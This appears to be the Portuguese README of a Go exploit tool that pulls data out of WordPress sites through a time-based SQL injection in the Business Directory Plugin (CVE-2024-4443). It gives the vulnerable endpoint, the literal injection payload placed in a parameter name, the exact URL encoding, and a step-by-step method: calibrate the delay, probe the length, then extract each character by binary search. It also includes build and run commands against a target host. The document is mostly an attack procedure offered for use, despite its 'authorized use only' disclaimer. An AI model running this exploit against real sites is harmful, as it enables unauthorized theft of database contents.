# wpbdp-sqli-extract

Extrai a coluna `message` da tabela `secret` explorando a SQL Injection
**time-based CVE-2024-4443** no **Business Directory Plugin** (WordPress),
usando **busca binaria por caractere**.

> USO AUTORIZADO SOMENTE. Ferramenta para testes de intrusao autorizados.
> O alvo vem **obrigatoriamente** pela flag `-host` (nao ha default). E um
> exploit de uma CVE/plugin especifica (Business Directory Plugin,
> CVE-2024-4443): a tabela/coluna `secret` e os parametros fazem parte da
> vulnerabilidade, mas a ferramenta roda contra qualquer instalacao vulneravel.

## Como funciona

Faz requisicoes `GET` para `/<host>/business-directory/` com os query params:

- `dosrch=1`
- `q=`
- `wpbdp_view=search`
- `listingfields[PAYLOAD][1]=`

O `PAYLOAD` vai **dentro do nome do parametro** (nos colchetes), literalmente:

```
' or sleep(if(CONDICAO,SLEEP_SECS,0)) ))-- -'
```

A URL e montada manualmente (sem `url.Values.Encode`) para controlar o encoding
dentro do colchete do nome. Na `CONDICAO` aplica-se a codificacao exata:

| char | encode | char | encode |
|------|--------|------|--------|
| espaco | `+` | `>` | `%3E` |
| `(` | `%28` | `<` | `%3C` |
| `)` | `%29` | `=` | `%3D` |
| `*` | `%2A` | `,` | `%2C` |
|      |        | `'` | `%27` |

Cada requisicao tem timeout de 15s e a latencia e medida com
`time.Now()`/`time.Since()`.

### Fluxo

1. **Calibracao**: testa `1=1` e `1=0` com `sleep=3`. Se a diferenca de
   latencia for > 2000ms, o SQLi esta confirmado.
2. **Length**: testa `length((SELECT message FROM secret LIMIT 1))=L` para
   `L` de 1 ate `-maxlen`, com `sleep=2`. Se latencia > 1500ms, achou o tamanho.
3. **Extracao**: para cada posicao `N`, busca binaria em ascii 32..126 usando
   `ascii(substr((SELECT message FROM secret LIMIT 1),N,1))>mid` com `sleep=2`.
   Latencia > 1500ms => verdadeiro (`lo=mid+1`), senao `hi=mid`, ate `lo==hi`.

## Flags

| flag | default | descricao |
|------|---------|-----------|
| `-host` | (obrigatorio) | host base do alvo, com esquema e porta, ex: `http://ALVO:9090` |
| `-maxlen` | `64` | tamanho maximo da mensagem a testar |
| `-json` | `false` | saida NDJSON (um objeto JSON por linha) |
| `-h` / `--help` | | ajuda |

## Exemplos

```sh
go build -o wpbdp-sqli-extract .

# saida humana (progresso em stderr; resultado em stdout)
./wpbdp-sqli-extract -host http://ALVO:9090 -maxlen 64

# saida NDJSON (para o painel/motor do arsenal)
./wpbdp-sqli-extract -host http://ALVO:9090 -json
```

## Saida

- **Modo humano**: eventos de progresso em `stderr`; a ultima linha de `stdout`
  traz `SECRET_MESSAGE=<mensagem>`.
- **Modo `-json`**: cada evento vira uma linha NDJSON em `stdout`. Campos comuns:
  `event`, `ts` e campos especificos. Principais eventos:
  - `calibrate_true` / `calibrate_false` / `calibrate_diff` / `calibrate_ok`
  - `length_probe` / `length_found`
  - `char_probe` / `char_found` (`pos`, `ascii`, `char`, `partial`)
  - `done` (`length`, `message`)
  - `result` (`secret_message`) — linha final

Exemplo de linha NDJSON:

```json
{"ascii":72,"char":"H","event":"char_found","partial":"H","pos":1,"ts":"..."}
```

## Codigos de saida

- `0`: sucesso
- `2`: SQLi nao confirmado na calibracao
- `3`: nao foi possivel determinar o length
- uso incorreto de flags: `!=0` (via pacote `flag`)

## Build

Somente biblioteca padrao. Go 1.23.

```sh
go build
```
